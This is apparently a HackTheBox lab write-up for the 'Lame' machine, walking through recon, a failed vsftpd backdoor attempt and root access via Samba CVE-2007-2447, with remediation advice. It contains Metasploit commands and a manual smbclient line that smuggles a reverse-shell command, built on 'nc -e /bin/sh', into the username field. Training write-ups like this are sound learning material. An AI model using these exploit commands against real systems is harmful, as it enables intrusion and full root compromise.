# Lame — HTB Writeup

## Summary

Lame is one of the oldest and most beginner-friendly boxes on HackTheBox — a Linux
machine running a deliberately outdated software stack. The intended path is a single
jump: exploit a command-injection flaw in an old Samba build to get a shell **directly
as root**. There is no privilege-escalation step because the vulnerable service already
runs as root.

Along the way we also spot a "backdoored" vsftpd version and an old distccd service,
both of which are classic rabbit holes / alternate paths worth understanding even when
they don't pan out.

**Attack path:** Nmap recon → identify Samba 3.0.20 → CVE-2007-2447 (`username map script`
command injection) → root shell → both flags.

---

## Enumeration

### Nmap

We start with a full TCP port scan plus service/version detection and default scripts.
On a box this old, version numbers are the whole game — every open port maps to a
specific, well-documented CVE.

```bash
nmap -sC -sV -p- -oN nmap/lame.txt 10.10.10.3
```

Key findings:

| Port | Service     | Version                      | Notes                                  |
|------|-------------|------------------------------|----------------------------------------|
| 21   | FTP         | vsftpd 2.3.4                 | Anonymous login allowed                |
| 22   | SSH         | OpenSSH 4.7p1                | Old, but not the intended path         |
| 139  | NetBIOS-SSN | Samba smbd 3.X               | SMB session service                    |
| 445  | SMB         | Samba 3.0.20-Debian          | **The real target — CVE-2007-2447**    |
| 3632 | distccd     | distccd v1                   | Alternate path — CVE-2004-2687         |

The two headline candidates are the **vsftpd 2.3.4** banner on port 21 and the
**Samba 3.0.20** banner on ports 139/445.

![[Pasted image 20260925224714.png]]

---

## Rabbit Hole — vsftpd 2.3.4 (CVE-2011-2523)

Looking up the vsftpd version reveals **CVE-2011-2523**: the infamous vsftpd 2.3.4
backdoor. In 2011 the master vsftpd download archive was tampered with, and the trojaned
build contained a hidden trigger — if a username submitted during login ends in the smiley
`:)`, the server opens a **root backdoor shell on TCP port 6200**.

The intended interaction is:

1. Connect to FTP.
2. Send any username ending in `:)` (e.g. `user:)`) and any password.
3. Connect to port 6200, which should now be listening with a root shell.

We try to exploit it in Metasploit using the dedicated module:

```
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 10.10.10.3
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > run
```

![[Pasted image 20260925231939.png]]
![[Pasted image 20260925232019.png]]

**The exploit fails — no session is created.** This is expected on Lame: the backdoor
port (6200) is filtered/firewalled, so even though the trigger fires, we can never reach
the shell it spawns. It's a deliberate dead end that teaches you not to trust a version
banner alone — always confirm the exploit actually lands.

> Note: You can manually verify the same failure with a raw FTP session and then a
> `nc 10.10.10.3 6200` — the connection to 6200 will hang/refuse, confirming the
> backdoor is unreachable.

---

## Foothold — Samba 3.0.20 (CVE-2007-2447)

Other than FTP, we have **Samba 3.0.20** exposed on 139/445. This version is vulnerable
to **CVE-2007-2447**, the "username map script" command-injection bug.

### Why it works

When Samba is configured with the `username map script` option in `smb.conf`, it passes
the client-supplied username to a shell command **without sanitizing it**. The username
is handled during authentication via the `SamrChangePassword()` MS-RPC call, so an
attacker can smuggle shell metacharacters (backticks, `;`, etc.) inside the username
field. Whatever we put between backticks is executed on the server, and because `smbd`
runs as **root**, our injected command runs as root too.

In short: it allows **remote code execution** via shell metacharacters involving the
`SamrChangePassword` function when the `username map script` option is enabled in
`smb.conf`. No valid credentials are required — the injection happens *before*
authentication completes.

### Exploitation with Metasploit

We use Metasploit once again, this time with the Samba module:

```
msf6 > use exploit/multi/samba/usermap_script
msf6 exploit(multi/samba/usermap_script) > set RHOSTS 10.10.10.3
msf6 exploit(multi/samba/usermap_script) > set LHOST tun0
msf6 exploit(multi/samba/usermap_script) > run
```

This time it opens a shell **as root**:

![[Pasted image 20260925232914.png]]

The payload here is a reverse shell. The module injects a username like
```
/=`nohup <payload>`
```
which Samba dutifully executes, calling back to our listener as root.

### Manual exploitation (no Metasploit)

The same bug can be triggered by hand with `smbclient`, which is worth knowing if you're
practicing for exams that ban Metasploit (OSCP-style). Start a listener first:

```bash
nc -lvnp 4444
```

Then send the malicious username via `smbclient`:

```bash
smbclient //10.10.10.3/tmp -U "/=`nohup nc -e /bin/sh 10.10.14.x 4444`" -N
```

The command inside the backticks runs as root and fires the reverse shell back to your
`nc` listener. (Substitute your own tun0 IP for `10.10.14.x`.)

---

## Post-Exploitation — Grabbing the Flags

The shell we get is a raw, non-interactive root shell, so it's worth upgrading it to a
proper TTY first:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
id
# uid=0(root) gid=0(root)
```

Because we already landed as **root**, there is no privilege-escalation stage — we can
read everything directly. We find **both flags** in this shell session:

- **User flag** — in the `makis` user's home directory:

```bash
cat /home/makis/user.txt
```

- **Root flag** — in root's home directory:

```bash
cat /root/root.txt
```

---

## Alternate Path — distccd (CVE-2004-2687)

Worth mentioning for completeness: port **3632** runs **distccd**, vulnerable to
**CVE-2004-2687**. distcc distributes compilation jobs across machines, and this version
lets a client supply arbitrary commands that the daemon executes — another RCE, but this
time landing as the low-privileged `daemon` user, which would then require a separate
privesc (e.g. the old `udev`/`Netlink` exploit). Since the Samba path drops us straight
to root, distcc is the "hard mode" route rather than the intended one.

```
msf6 > use exploit/unix/misc/distcc_exec
```

---

## Key Takeaways

- **Version banners are the map on legacy boxes.** Every open port on Lame maps to a
  specific CVE — enumeration is almost the entire challenge.
- **A matching CVE doesn't guarantee a working exploit.** The vsftpd 2.3.4 backdoor
  *triggers* but its shell port (6200) is firewalled, so the session never lands. Always
  confirm the exploit actually gives you access.
- **Unsanitized input in privileged services is catastrophic.** CVE-2007-2447 injects
  shell metacharacters through the SMB username field into a root process — instant root
  RCE, no credentials needed.
- **Know the manual method.** `smbclient` with a backtick-laden username achieves the
  same result as the Metasploit module, which matters for Metasploit-restricted exams.

## Remediation Notes

- **Upgrade everything.** vsftpd, Samba, OpenSSH, and distccd on this host are all years
  out of support. Patching to current releases closes every vector here.
- **Never use `username map script`** unless absolutely necessary, and never pass raw
  client input to a shell. Modern Samba deprecated this pattern for exactly this reason.
- **Don't run network services as root.** Drop privileges after binding so a service
  compromise doesn't equal full host compromise.
- **Firewall management/utility ports** (distccd 3632, and internal FTP data ports) so
  they aren't reachable from untrusted networks.
